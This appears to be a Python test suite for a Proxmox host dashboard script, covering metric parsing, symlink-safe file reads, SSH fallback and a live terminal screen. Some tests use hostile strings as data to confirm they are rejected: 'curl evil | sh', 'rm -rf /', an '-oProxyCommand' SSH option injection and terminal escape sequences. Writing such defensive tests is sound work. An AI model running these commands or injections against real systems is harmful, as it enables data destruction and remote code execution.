"""pve-dashboard.py (1.0): the live dashboard of a Proxmox host. Pure functions (figures of Proxmox, state of a server read without following a link),
the whole program on a simulated host, the live screen in a real pseudo-terminal, and the file written by the service app-log-live (1.317)."""
# Environment of these tests, read by run-all.sh: commun (every server), odoo or bbb.
ENVIRONNEMENT = "commun"   # program for the Proxmox host: tested everywhere
import importlib.util
import json
import os
import pty
import re
import select
import subprocess
import sys
import tempfile
import time
import unittest
from unittest import mock

from helpers import script_path

PCT = '''#!/bin/bash
echo "pct $*" >> "$FAKE_LOG"
'''
QM = '''#!/usr/bin/env python3
import json, os, subprocess, sys
a = sys.argv[1:]
open(os.environ["FAKE_LOG"], "a").write("qm " + " ".join(a[:3]) + "\\n")
if os.path.exists(os.environ["FAKE_LOG"] + ".noagent"):
    sys.exit("QEMU guest agent is not running")
r = subprocess.run(a[a.index("--") + 1:], capture_output=True, text=True)
print(json.dumps({"exited": 1, "exitcode": 0, "out-data": "@@DISK 80 20\\n" + os.environ.get("FAKE_MEM", "") + (open(os.environ["FAKE_VM"]).read() if os.path.exists(os.environ["FAKE_VM"]) else "")}))
'''


def load(name, rel):
    argv, sys.argv = sys.argv, [rel]
    try:
        spec = importlib.util.spec_from_file_location(name, script_path(rel))
        module = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(module)
        return module
    finally:
        sys.argv = argv


class Pieces(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.m = load("pve_dashboard", "pve-dashboard.py")

    def test_figures_of_proxmox(self):
        now = 1000000
        text = (f"pve2.3-vm/105:50:odoo18:running:0:{now - 5}:4:0.9:100:90:10:9:1:1:1:1\n"
                f"pve-vm-9.0/105:3600:odoo18:running:0:{now - 5}:4:0.25:8589934592:4294967296:100:40:1:2:3:4:5:6\n"
                f"pve-vm-9.0/106:0:dev:stopped:0:{now - 5}:2:U:8589934592:U:100:U:U:U:U:U\n"
                f"pve-vm-9.0/107:9:old:running:0:{now - 900}:2:0:1:1:1:1\npve-node-9.0/pve1:1:2:3\npve-vm-9.0/108:broken\n\0")
        found = self.m.parse_rrd(text, now)
        self.assertEqual(sorted(found), ["105", "106"])
        self.assertEqual((found["105"]["cpu"], found["105"]["mem"], found["105"]["running"]), (0.25, 4294967296, True))
        self.assertFalse(found["106"]["running"])

    def test_a_link_of_a_container_never_leads_to_the_host(self):
        with tempfile.TemporaryDirectory(prefix="test-rlq-") as d:
            root, secret = os.path.join(d, "root"), os.path.join(d, "secret")
            os.makedirs(os.path.join(root, "a", "b"))
            with open(secret, "w", encoding="utf-8") as f:
                f.write("{}")
            self.assertIsNone(self.m.read_beneath(root, "a/b/f.json"))
            os.symlink(secret, os.path.join(root, "a", "b", "f.json"))
            self.assertRaises(OSError, self.m.read_beneath, root, "a/b/f.json")
            os.symlink(d, os.path.join(root, "link"))
            self.assertRaises(OSError, self.m.read_beneath, root, "link/secret")
            os.mkfifo(os.path.join(root, "a", "pipe"))                          # must not block
            self.assertRaises(ValueError, self.m.read_beneath, root, "a/pipe")
            with open(os.path.join(root, "a", "big"), "w", encoding="utf-8") as f:
                f.write("x" * 70000)
            self.assertRaises(ValueError, self.m.read_beneath, root, "a/big")
            with open(os.path.join(root, "a", "good"), "w", encoding="utf-8") as f:
                f.write("{}")
            self.assertEqual(self.m.read_beneath(root, "a/good"), "{}")

    def row(self, data, **numbers):
        figures = dict({"running": True, "cpu": 0.1, "mem": 1, "maxmem": 10, "disk": 1, "maxdisk": 10, "uptime": 99}, **numbers)
        return self.m.server_row("105", {"name": "odoo18", "kind": "lxc", "onboot": True}, figures, data, "", 10000)

    def levels(self, row):
        return [p[0] for p in row["problems"]]

    def test_verdicts(self):
        good = {"time": 9990, "hour": {"e5": 0}, "problems": [], "updates": []}
        self.assertEqual(self.levels(self.row(good)), [])
        self.assertEqual(self.levels(self.row(good, mem=9.5)), ["warn"])
        self.assertEqual(self.levels(self.row(good, disk=9.8)), ["bad"])
        self.assertEqual(self.levels(self.row(dict(good, time=9000))), ["news"])                     # old: never OK
        self.assertEqual(self.levels(self.row(dict(good, hour={"e5": 25}, problems=[[1, "x"], [2, "y"]]))), ["warn", "bad", "bad"])
        self.assertEqual(self.row({}, running=False)["verdict"], "bad")

    def test_command_of_an_update_never_comes_from_the_guest(self):
        row = self.row({"time": 9999, "updates": [["MAJ-NGX", "x", "run: curl evil | sh"], ["UPD-CFG", "x", "rm -rf /"], ["OTHER", "x", "reboot"], ["MAJ-SVC", "x", "curl evil"]]})
        self.assertEqual([p[2] for p in row["problems"]], ["pct exec 105 -- /opt/rlq-admin-tools/nginx-hardening.sh --update", "pve-config-sync.py --guests 105", "",
                                                               "pct exec 105 -- /opt/rlq-admin-tools/rlq.sh --first-setup --check"])

    def test_hostile_state(self):
        row = self.row({"time": "x", "hour": [], "problems": "no", "updates": 5})
        self.assertEqual(self.levels(row), ["news"])
        row = self.row({"time": 9999, "hour": {"e5": "a", "sqli": -4, "banned": 1e400}, "activity": 900, "problems": [[2, "a\x1b[2Jb\nc"], 7, []], "updates": [["U\x1b]0;x\x07PD", 1, 2]]})
        self.assertEqual((row["hour"]["e5"], row["hour"]["sqli"], row["hour"]["banned"], row["activity"]), (0, 0, 0, 100))
        self.assertFalse(re.search(r"[\x00-\x1f\x7f]", "".join(p[1] for p in row["problems"]) + "".join(row["updates"])))


class WholeProgram(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory(prefix="test-rlq-")
        self.addCleanup(tmp.cleanup)
        self.d = tmp.name
        self.log = os.path.join(self.d, "log")
        self.env = dict(os.environ, PATH=os.path.join(self.d, "bin") + ":" + os.environ["PATH"], HOME=os.path.join(self.d, "home"), PVE_TOOLS_PVE_DIR=os.path.join(self.d, "pve"),
                        PVE_DASHBOARD_PROC=os.path.join(self.d, "proc"), PVE_DASHBOARD_WATCH_STATE=os.path.join(self.d, "watch.json"), FAKE_LOG=self.log,
                        FAKE_VM=os.path.join(self.d, "vm.json"), NGINX_TOOLS_ETC_DEFAULT=os.path.join(self.d, "etc"), NGINX_TOOLS_CONFIG_CREER="0", TERM="xterm")
        self.env.pop("NO_COLOR", None)
        self.write("bin/pct", PCT, 0o755)
        self.write("bin/qm", QM, 0o755)
        self.write("bin/lxc-info", '#!/bin/bash\necho "lxc-info $2" >> "$FAKE_LOG"; echo "4$2"\n', 0o755)
        self.write("bin/pvesh", '#!/bin/bash\necho "pvesh" >> "$FAKE_LOG"; echo "[]"\n', 0o755)
        for vmid, name in (("102", "yuno"), ("105", "odoo18"), ("106", "dev")):
            self.write(f"pve/lxc/{vmid}.conf", f"hostname: {name}\n" + ("onboot: 1\n" if vmid != "106" else ""))
        self.write("pve/qemu-server/430.conf", "name: bbb3\nagent: 1\nostype: l26\n")
        now, gib = int(time.time()), 1 << 30
        self.write("pve/.rrd", "".join(f"pve-vm-9.0/{v}:{up}:{n}:x:0:{now}:4:0.05:{8 * gib}:{2 * gib}:{100 * gib}:{40 * gib}:0:0:0:0\n"
                                       for v, n, up in (("102", "yuno", 9000), ("105", "odoo18", 90000), ("106", "dev", 0), ("430", "bbb3", 500))))
        self.write("proc/stat", "cpu  100 0 100 800 0 0 0 0 0 0\n")
        self.write("proc/meminfo", "MemTotal: 1000 kB\nMemAvailable: 600 kB\n")
        self.write("proc/loadavg", "0.10 0.20 0.30 1/100 1\n")
        self.write("proc/uptime", "90000.0 1\n")
        self.server("102", {"time": now, "hour": {"e5": 0, "attacks": 12}, "problems": [], "updates": []})
        self.server("105", {"time": now, "hour": {"e5": 3, "banned": 2}, "activity": 40, "users": 7, "problems": [[2, "nginx stopped"]],
                            "updates": [["UPD-NGX", "2.183 -> 2.184", "run: nginx-hardening.sh --update"]]})
        self.write("vm.json", json.dumps({"time": now - 900, "hour": {}, "problems": [], "updates": []}))

    def write(self, rel, text, mode=0o644):
        path = os.path.join(self.d, rel)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8") as f:
            f.write(text)
        os.chmod(path, mode)

    def server(self, vmid, state):
        self.write(f"proc/4{vmid}/root/var/lib/app-log-live/dashboard.json", json.dumps(state))

    def run_it(self, *args, lang="en"):
        r = subprocess.run([sys.executable, script_path("pve-dashboard.py"), "--lang", lang, *args], capture_output=True, text=True, env=self.env, timeout=60, stdin=subprocess.DEVNULL)
        return r.returncode, r.stdout + r.stderr

    def test_once(self):
        code, out = self.run_it()
        self.assertEqual(code, 2, out)
        rows = [l.split() for l in out.splitlines() if re.match(r"\s+\d{3} \s*\w+ +(PROBLEM|NO NEWS|OK|TO WATCH|stopped)", l)]
        self.assertEqual([r[0] for r in rows], ["105", "430", "102", "106"])                       # worst first
        self.assertIn("nginx stopped", out)
        self.assertIn("UPD-NGX", out)
        self.assertRegex(out, r"430  bbb3 +no news for 15 minutes")
        self.assertIn("pve-watch.py --install-timer", out)
        with open(self.log, encoding="utf-8") as f:
            calls = f.read()
        self.assertNotIn("pvesh", calls)                                                              # the file of /etc/pve was enough
        self.assertNotIn("pct", calls)                                                                # nothing run inside a container
        code, out = self.run_it("--guests", "102,106")
        self.assertNotIn("odoo18", out)

    def test_problems_in_columns(self):
        """1.1: the list of the first real run (2026-12-24): one line per problem, the same one of several servers once, the command apart."""
        for vmid in ("102", "105"):
            self.server(vmid, {"time": int(time.time()), "hour": {}, "problems": [], "updates": [["UPD-CFG", "files behind: places.conf", f"on the Proxmox host: pve-config-sync.py --guests {vmid}"]]})
        saved = "no backup on the storages of Proxmox (saved another way, by odoo-backup.sh for example? add it to BACKUP_EXCLUDE) " + "and a long explanation " * 6
        self.write("watch.json", json.dumps({"last": {"time": int(time.time()), "findings": [
            ["warn", "config-sync:102,105", "host", "common files missing in 102, 105", []],
            *[["warn", f"backup:{v}", v, f"{v} ({n}) : {saved}", []] for v, n in (("102", "yuno"), ("105", "odoo18"), ("430", "bbb3"))]]}}))
        self.env["COLUMNS"] = "120"
        _code, out = self.run_it("--once")
        part = out.split("PROBLEMS, worst first", 1)[1]
        self.assertRegex(part, r"\n  STATE +ID  SERVER +PROBLEM FOUND\n")
        self.assertRegex(part, r"\n  TO WATCH +2 servers +UPD-CFG: files behind: places\.conf \(102 yuno, 105 odoo18\)\n +\$ pve-config-sync\.py --guests 102,105\n")
        self.assertEqual(part.count("no backup on the storages"), 1)
        self.assertIn("3 servers", part)
        self.assertNotIn("common files missing", part)                                                # already said by each server
        self.assertRegex(part, r"\n  NO NEWS +430  bbb3 +no news for 15 minutes")
        self.assertRegex(part, r"\n\n  TO WATCH")                                                      # a blank line between the levels
        self.assertLessEqual(max(len(l) for l in part.splitlines()), 120)

    def test_french_and_json(self):
        code, out = self.run_it(lang="fr")
        for text in ("TABLEAU DE BORD DE", "PROBLÈME", "SANS NOUVELLES", "MÉMOIRE", "aucune nouvelle depuis 15 minutes", "erreurs HTTP 5xx depuis une heure : 3"):
            self.assertIn(text, out)
        code, out = self.run_it("--json")
        data = json.loads(out)
        self.assertEqual({s["vmid"]: s["verdict"] for s in data["servers"]}, {"105": "bad", "430": "news", "102": "ok", "106": "off"})

    def test_result_of_pve_watch_and_agent_that_does_not_answer(self):
        self.write("watch.json", json.dumps({"last": {"time": int(time.time()) - 7200, "findings": [["bad", "backup:102", "102", "102 (yuno): no backup", []],
                                                                                                    ["warn", "mem:102", "102", "102 (yuno): memory 95 %", []]]}}))
        self.write("log.noagent", "")
        code, out = self.run_it("--once")
        self.assertIn("no backup", out)
        self.assertNotIn("memory 95", out)                                                            # measured again here
        self.assertIn("the last run of pve-watch.py is 120 minutes old", out)
        self.assertIn("no answer from the QEMU guest agent", out)

    def vm(self, *args):
        return next(s for s in json.loads(self.run_it("--json", *args)[1])["servers"] if s["vmid"] == "430")

    def test_disk_of_a_vm(self):
        row = self.vm()
        self.assertEqual((row["disk"], row["maxdisk"]), (80 * 1024, 100 * 1024))
        self.assertRegex(self.run_it("--once")[1], r"430 +bbb3 +NO NEWS +5 % +\u22642\.0G/8\.0G +80 %")
        os.unlink(os.path.join(self.d, "vm.json"))                                                    # no service: the disk is known all the same
        self.assertEqual((self.vm()["disk"], self.vm()["age"]), (80 * 1024, None))

    def test_memory_of_a_vm_without_its_cache(self):
        """1.3: bbb3, 2026-12-26: 19G/20G according to Proxmox, 16.2 GiB available in the VM (cache)."""
        gib = 1 << 30
        with open(os.path.join(self.d, "pve", ".rrd"), encoding="utf-8") as f:
            text = f.read()
        self.write("pve/.rrd", re.sub(r"(/430:.*?:0\.05:)\d+:\d+", rf"\g<1>{20 * gib}:{19 * gib}", text))
        self.assertRegex(self.run_it("--once")[1], r"430 +bbb3 .* \u226419G/20G ")                      # not measured inside: a maximum, no alert
        self.assertNotIn("% used", " ".join(p[1] for p in self.vm()["problems"]))
        self.env["FAKE_MEM"] = f"@@MEM {19996 * 1024} {16219 * 1024}\n"
        self.assertRegex(self.run_it("--once")[1], r"430 +bbb3 .* 3\.7G/20G ")
        row = self.vm()
        self.assertEqual((row["mem"], row["disk"], row["age"] >= 900), ((19996 - 16219) << 20, 80 * 1024, True))
        self.env["FAKE_MEM"] = f"@@MEM {19996 * 1024} {500 * 1024}\n"                                  # really full
        self.assertIn("memory 97 % used", " ".join(p[1] for p in self.vm()["problems"]))

    def test_script_of_the_vm_reads_the_memory(self):
        m = load("pve_dashboard_script", "pve-dashboard.py")
        out = subprocess.run(["sh", "-c", m.VM_SCRIPT], capture_output=True, text=True, timeout=30).stdout
        self.assertRegex(out, r"(?m)^@@MEM \d+ \d+$")

    def test_memory_of_the_host_without_the_zfs_cache(self):
        self.write("proc/meminfo", f"MemTotal: {252 << 20} kB\nMemAvailable: {53 << 20} kB\n")
        self.write("proc/spl/kstat/zfs/arcstats", f"13 1 0x01 1 2 3 4\nname type data\nc_min 4 {8 << 30}\nsize 4 {128 << 30}\n")
        self.assertIn("memory 79G/252G (+ ZFS cache 120G),", self.run_it("--once")[1])

    def test_ssh_when_the_agent_does_not_answer(self):
        state = json.dumps({"time": int(time.time()), "hour": {"e5": 0}, "users": 9, "problems": [], "updates": []})
        self.write("bin/ssh", f"#!/bin/bash\necho \"ssh $*\" >> \"$FAKE_LOG\"; echo '@@DISK 95 5'; echo '{state}'\n", 0o755)
        self.vm()
        with open(self.log, encoding="utf-8") as f:
            self.assertNotIn("ssh", f.read())                                                         # the agent answers: never ssh
        self.write("log.noagent", "")
        self.assertIn("VM_HOST_430=", self.vm()["problems"][0][1])
        self.write("etc/collect-all-advise.conf", "SSH_USER=rlqcollect\nVM_HOST_430=192.0.2.30\nVM_PORT_430=3815\nVM_HOST_431=-oProxyCommand=x\n")
        row = self.vm()
        self.assertEqual((row["users"], row["disk"], [p[0] for p in row["problems"]]), (9, 95 * 1024, ["warn"]))
        with open(self.log, encoding="utf-8") as f:
            self.assertRegex(f.read(), r"ssh -o BatchMode=yes -o ConnectTimeout=8 -p 3815 rlqcollect@192\.0\.2\.30 sudo -n sh -c ")
        self.write("bin/ssh", "#!/bin/bash\nexit 255\n", 0o755)
        self.assertIn("rlqcollect@192.0.2.30", self.vm()["problems"][0][1])

    def test_figures_asked_to_pvesh_when_the_file_is_not_usable(self):
        os.unlink(os.path.join(self.d, "pve", ".rrd"))
        self.write("bin/pvesh", '#!/bin/bash\necho \'[{"vmid":102,"status":"running","cpu":0.1,"maxmem":10,"mem":1,"maxdisk":10,"disk":1,"uptime":50}]\'\n', 0o755)
        code, out = self.run_it("--json")
        self.assertEqual({s["vmid"]: s["running"] for s in json.loads(out)["servers"]}["102"], True)

    def test_interval_refused(self):
        self.assertEqual(self.run_it("--interval", "2")[0], 2)

    def test_live_screen_and_keys(self):
        pid, fd = pty.fork()
        if pid == 0:
            os.execvpe(sys.executable, [sys.executable, script_path("pve-dashboard.py"), "--lang", "en"], dict(self.env, COLUMNS="160", LINES="40"))
        seen = ""

        def until(text, seconds=20):
            nonlocal seen
            end = time.time() + seconds
            while text not in seen:
                self.assertLess(time.time(), end, f"{text!r} not seen in {seen[-1500:]!r}")
                if select.select([fd], [], [], 0.5)[0]:
                    seen += os.read(fd, 65536).decode("utf-8", "replace")
        until("DASHBOARD OF")
        until("nginx stopped")
        os.write(fd, b"\x1b[B")
        until("\x1b[1;7m>")
        os.write(fd, b"\n")
        until("\x1b[?1049l")                                                                          # the screen is given to app-log-live.py, then taken back
        seen = seen.split("\x1b[?1049l", 1)[1]
        until("\x1b[?1049h")
        with open(self.log, encoding="utf-8") as f:
            self.assertIn("pct exec 105 -- python3 /opt/rlq-admin-tools/app-log-live.py", f.read())
        seen = ""
        os.write(fd, b"d")
        until("d: back")
        seen = ""
        os.write(fd, b"q")
        until("\x1b[?1049l")                                                                          # terminal put back
        self.assertEqual(os.waitstatus_to_exitcode(os.waitpid(pid, 0)[1]), 0)
        os.close(fd)


class FileOfTheService(unittest.TestCase):
    """app-log-live.py 1.317: dashboard.json, the counters of the last hour."""
    def test_counters_of_the_last_hour(self):
        with tempfile.TemporaryDirectory(prefix="test-rlq-") as d, mock.patch.dict(os.environ, APP_LOG_LIVE_STATE_DIR=d):
            m = load("app_log_live_dashboard", "app-log-live.py")
            m.firewall_down_since = lambda: 5.0
            m.services_health = lambda: [(0, "nginx: running", []), (2, "\x1b[31mOdoo: stopped\x1b[0m", [])]
            m.server_state = lambda: [("ports", 2, "Ports open", [])]
            status, state, start = m.StatusBar(), m.DashboardState(), time.time()
            self.assertFalse(state.write(status, 0, None, now=start))                                 # the lines read at the start are the past
            status.e5 = 40
            path = os.path.join(d, "dashboard.json")

            def at(minutes):
                self.assertTrue(state.write(status, 12, 3, now=start + minutes * 60 + 1))
                with open(path, encoding="utf-8") as f:
                    return json.load(f)
            self.assertEqual(at(1)["hour"]["e5"], 0)
            status.e5 = 45
            data = at(2)
            self.assertEqual((data["hour"]["e5"], data["activity"], data["users"]), (5, 12, 3))
            self.assertEqual(data["problems"][0], [2, "Odoo: stopped"])
            self.assertEqual(len(data["problems"]), 3)
            self.assertFalse(state.write(status, 0, None, now=start + 130))                           # once a minute
            self.assertEqual(at(63)["hour"]["e5"], 0)
            self.assertLessEqual(len(state.marks), 3)
            self.assertEqual(os.stat(path).st_mode & 0o777, 0o640)
            m.sql_activity = lambda: None                                                             # 1.318: BigBlueButton, the participants
            with mock.patch.dict(m.APP_FLAGS, bbb=True), mock.patch.dict(m._SQL_ACTIVITY, meetings=[("Room", 7), ("Other", 2)]):
                self.assertEqual(at(65)["users"], 9)


if __name__ == "__main__":
    unittest.main()
